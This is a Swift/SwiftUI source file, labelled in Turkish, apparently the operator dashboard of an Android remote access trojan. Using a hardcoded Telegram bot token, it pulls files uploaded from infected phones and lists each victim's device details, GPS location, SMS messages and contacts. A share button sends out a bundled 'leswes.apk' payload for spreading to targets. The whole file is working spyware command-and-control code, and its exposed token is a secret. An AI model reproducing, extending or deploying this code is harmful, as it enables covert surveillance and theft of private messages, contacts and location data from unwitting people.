import Foundation
import SwiftUI
import UIKit

struct Cihaz: Codable, Identifiable {
    var id: Int
    let device_id: String
    var name: String?
    var model: String?
    var manufacturer: String?
    var android_version: String?
    var sdk: Int?
    var ram_total: Int64?
    var ram_avail: Int64?
    var storage_total: Int64?
    var storage_free: Int64?
    var screen_res: String?
    var network_type: String?
    var location_lat: Double?
    var location_lon: Double?
    var sms_list: [SmsItem]?
    var contacts_list: [ContactItem]?

    struct SmsItem: Codable { var address: String?; var body: String? }
    struct ContactItem: Codable { var name: String?; var number: String? }
}

struct SmsWrapper: Codable { let device_id: String; let sms: [Cihaz.SmsItem] }
struct ContactWrapper: Codable { let device_id: String; let contacts: [Cihaz.ContactItem] }

struct TelegramUpdate: Codable { let update_id: Int; let message: TelegramMessage? }
struct TelegramMessage: Codable { let message_id: Int; let document: TelegramDoc? }
struct TelegramDoc: Codable { let file_id: String; let file_name: String? }
struct TelegramResp: Codable { let ok: Bool; let result: [TelegramUpdate]? }
struct TelegramFileResp: Codable { let ok: Bool; let result: TelegramFile? }
struct TelegramFile: Codable { let file_path: String? }

enum CihazlarAPI {
    static let token = "9021287879:AAHMAzQZQ0wxS9GUGRAxwXkctngsI7Dq28c"
    static let api = "https://api.telegram.org/bot\(token)/"
    static var lastOffset: Int = 0

    static func listele() async throws -> [Cihaz] {
        var comp = URLComponents(string: api + "getUpdates")!
        comp.queryItems = [
            URLQueryItem(name: "offset", value: "\(lastOffset)"),
            URLQueryItem(name: "limit", value: "100"),
            URLQueryItem(name: "timeout", value: "10")
        ]
        guard let url = comp.url else { throw URLError(.badURL) }
        
        let (data, resp) = try await URLSession.shared.data(from: url)
        guard let http = resp as? HTTPURLResponse, (200..<300).contains(http.statusCode) else {
            throw URLError(.badServerResponse)
        }
        
        let telegramResp = try JSONDecoder().decode(TelegramResp.self, from: data)
        var cihazlar: [Cihaz] = []
        
        for update in (telegramResp.result ?? []).reversed() {
            lastOffset = max(lastOffset, update.update_id + 1)
            
            guard let msg = update.message, let doc = msg.document else { continue }
            
            let getFileUrl = URL(string: api + "getFile?file_id=" + doc.file_id)!
            let (fileData, _) = try await URLSession.shared.data(from: getFileUrl)
            guard let fileResp = try? JSONDecoder().decode(TelegramFileResp.self, from: fileData),
                  let path = fileResp.result?.file_path else { continue }
            
            let dlUrl = URL(string: "https://api.telegram.org/file/bot\(token)/\(path)")!
            let (docData, _) = try await URLSession.shared.data(from: dlUrl)
            
            switch doc.file_name {
            case "device_info.json":
                if var cihaz = try? JSONDecoder().decode(Cihaz.self, from: docData) {
                    cihaz.id = msg.message_id
                    if !cihazlar.contains(where: { $0.device_id == cihaz.device_id }) {
                        cihazlar.append(cihaz)
                    }
                }
            case "sms.json":
                if let wrapper = try? JSONDecoder().decode(SmsWrapper.self, from: docData) {
                    if let idx = cihazlar.firstIndex(where: { $0.device_id == wrapper.device_id }) {
                        cihazlar[idx].sms_list = wrapper.sms
                    }
                }
            case "contacts.json":
                if let wrapper = try? JSONDecoder().decode(ContactWrapper.self, from: docData) {
                    if let idx = cihazlar.firstIndex(where: { $0.device_id == wrapper.device_id }) {
                        cihazlar[idx].contacts_list = wrapper.contacts
                    }
                }
            default: break
            }
        }
        return cihazlar
    }

    static func apkIndir() async throws -> URL {
        guard let bundleURL = Bundle.main.url(forResource: "leswes", withExtension: "apk") else {
            throw URLError(.fileDoesNotExist)
        }
        let dst = FileManager.default.temporaryDirectory.appendingPathComponent("leswes.apk")
        try? FileManager.default.removeItem(at: dst)
        try FileManager.default.copyItem(at: bundleURL, to: dst)
        return dst
    }
}

struct ATRATView: View {
    @AppStorage("accentHex") private var accentHex = Theme.defaultHex
    @State private var cihazlar: [Cihaz] = []
    @State private var yukleniyor = false
    @State private var hata: String? = nil
    @State private var apkHazir: URL? = nil
    @State private var apkYukleniyor = false
    @State private var paylas = false

    var body: some View {
        let accent = Color(hex: accentHex)
        ScrollView {
            VStack(spacing: 10) {
                ATCard(title: "APK", accent: accent) {
                    Button { Task { await apkIndir() } } label: {
                        HStack {
                            Image(systemName: "square.and.arrow.up")
                            Text(apkYukleniyor ? "Hazırlanıyor..." : "leswes.apk Gönder")
                                .font(.subheadline.weight(.semibold))
                        }
                        .frame(maxWidth: .infinity)
                        .padding(.vertical, 10)
                        .background(LinearGradient(colors: [accent.opacity(0.9), accent.opacity(0.55)], startPoint: .topLeading, endPoint: .bottomTrailing))
                        .foregroundColor(.white)
                        .clipShape(RoundedRectangle(cornerRadius: 10, style: .continuous))
                    }
                    .buttonStyle(.plain)
                    .disabled(apkYukleniyor)

                    if let apkHazir {
                        Text(apkHazir.lastPathComponent).font(.caption2.monospaced()).foregroundColor(.gray)
                    }
                }

                ATCard(title: "Cihazlar (\(cihazlar.count))", accent: accent) {
                    HStack {
                        Text("Sıra: son gelen").font(.caption2).foregroundColor(.gray)
                        Spacer()
                        Button { Task { await listele() } } label: {
                            Image(systemName: "arrow.clockwise").font(.caption.weight(.bold))
                        }
                        .buttonStyle(.plain).disabled(yukleniyor)
                    }
                    if let hata { Text(hata).font(.caption).foregroundColor(.red) }

                    ForEach(Array(cihazlar.enumerated()), id: \.element.id) { idx, c in
                        NavigationLink { CihazDetayView(cihaz: c) } label: {
                            VStack(alignment: .leading, spacing: 2) {
                                Text("\(idx + 1). cihaz (\(c.name ?? c.device_id))")
                                    .font(.footnote.weight(.semibold)).foregroundColor(.primary)
                                Text("\(c.manufacturer ?? "?") \(c.model ?? "") · Android \(c.android_version ?? "?")")
                                    .font(.caption2).foregroundColor(.gray)
                            }
                            .frame(maxWidth: .infinity, alignment: .leading).padding(.vertical, 4)
                        }
                        Divider().opacity(0.2)
                    }

                    if cihazlar.isEmpty && !yukleniyor {
                        Text("Henüz cihaz yok").font(.caption).foregroundColor(.gray)
                    }
                }
            }
            .padding(10)
        }
        .sheet(isPresented: $paylas) {
            if let apkHazir { ShareSheet(items: [apkHazir]) }
        }
        .task { await listele() }
    }

    private func listele() async {
        yukleniyor = true; hata = nil
        defer { yukleniyor = false }
        do { cihazlar = try await CihazlarAPI.listele() }
        catch { hata = "Liste: \(error.localizedDescription)" }
    }

    private func apkIndir() async {
        apkYukleniyor = true; hata = nil
        defer { apkYukleniyor = false }
        do { apkHazir = try await CihazlarAPI.apkIndir(); paylas = true }
        catch { hata = "APK: \(error.localizedDescription)" }
    }
}

struct CihazDetayView: View {
    let cihaz: Cihaz
    @AppStorage("accentHex") private var accentHex = Theme.defaultHex

    var body: some View {
        let accent = Color(hex: accentHex)
        ScrollView {
            VStack(spacing: 10) {
                ATCard(title: "Cihaz", accent: accent) {
                    ATRow(key: "Ad", value: cihaz.name ?? "-")
                    ATRow(key: "Model", value: "\(cihaz.manufacturer ?? "") \(cihaz.model ?? "")")
                    ATRow(key: "Android", value: "\(cihaz.android_version ?? "-") (SDK \(cihaz.sdk ?? 0))")
                    ATRow(key: "ID", value: cihaz.device_id)
                }
                ATCard(title: "Donanım", accent: accent) {
                    ATRow(key: "RAM", value: "\(bytes(cihaz.ram_total)) / boş \(bytes(cihaz.ram_avail))")
                    ATRow(key: "Depolama", value: "\(bytes(cihaz.storage_total)) / boş \(bytes(cihaz.storage_free))")
                    ATRow(key: "Ekran", value: "\(cihaz.screen_res ?? "-")")
                }
                ATCard(title: "Ağ & Konum", accent: accent) {
                    ATRow(key: "Bağlantı", value: cihaz.network_type ?? "-")
                    ATRow(key: "lat/lon", value: "\(cihaz.location_lat ?? 0), \(cihaz.location_lon ?? 0)")
                }
                if let sms = cihaz.sms_list, !sms.isEmpty {
                    ATCard(title: "SMS (\(sms.count))", accent: accent) {
                        ForEach(Array(sms.enumerated()), id: \.offset) { _, s in
                            VStack(alignment: .leading, spacing: 2) {
                                Text(s.address ?? "Bilinmeyen").font(.caption.bold()).foregroundColor(.blue)
                                Text(s.body ?? "").font(.footnote)
                            }
                            .frame(maxWidth: .infinity, alignment: .leading)
                            .padding(.vertical, 4)
                            Divider().opacity(0.1)
                        }
                    }
                }
                if let cs = cihaz.contacts_list, !cs.isEmpty {
                    ATCard(title: "Kişiler (\(cs.count))", accent: accent) {
                        ForEach(Array(cs.enumerated()), id: \.offset) { _, c in
                            HStack {
                                Text(c.name ?? "-").font(.footnote)
                                Spacer()
                                Text(c.number ?? "").font(.system(.footnote, design: .monospaced)).foregroundColor(.gray)
                            }
                            .padding(.vertical, 2)
                            Divider().opacity(0.1)
                        }
                    }
                }
            }
            .padding(10)
        }
        .navigationTitle(cihaz.name ?? cihaz.device_id)
    }

    private func bytes(_ b: Int64?) -> String {
        guard let b else { return "-" }
        let f = ByteCountFormatter(); f.countStyle = .memory
        return f.string(fromByteCount: b)
    }
}

struct ShareSheet: UIViewControllerRepresentable {
    let items: [Any]
    func makeUIViewController(context: Context) -> UIActivityViewController {
        UIActivityViewController(activityItems: items, applicationActivities: nil)
    }
    func updateUIViewController(_ vc: UIActivityViewController, context: Context) {}
}
